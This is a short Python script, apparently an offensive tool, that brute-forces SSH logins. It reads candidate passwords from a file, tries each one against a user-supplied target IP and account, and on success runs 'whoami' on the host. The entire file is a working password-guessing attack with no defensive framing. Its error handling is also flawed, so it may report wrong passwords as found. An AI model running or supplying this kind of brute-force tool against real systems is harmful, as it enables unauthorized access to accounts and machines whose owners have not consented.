#! /usr/bin/python

import pexpect

PROMPT = ['# ', '>>> ', '> ', '\$ ']

def send_command(child, cmd):
    child.sendline(cmd)
    child.expect(PROMPT)
    print(child.before)

def connect(user, host, password):
    ssh_newkey = 'Are you sure you want to continue connecting ?'
    connStr = 'ssh ' + user + '@' + host
    child = pexpect.spawn(connStr)
    ret = child.expect([pexpect.TIMEOUT, ssh_newkey, '[P|p]assword: '])
    if ret == 0:
        print('[-] Error Connecting')
        return
    if ret == 1:
        child.sendline('yes')
        ret = child.expect([pexpect.TIMEOUT, '[P|p]assword: '])
        if ret == 0:
            print('[-] Error Connecting')
            return
    child.sendline(password)
    child.expect(PROMPT, timeout=0.5)
    return child

def main():
    host = raw_input('Enter Host target IP to brute force: ')
    user = raw_input('Enter user account you want to brute force: ')
    file = open('passwords.txt', 'r')
    for password in file.readlines():
        password = password.strip('\n')
        try:
            child = connect(user, host, password)
            print('[+] Password Found: ' + password)
            send_command(child, 'whoami')
        except:
            print('[-] Wrong password: ' + password)

main()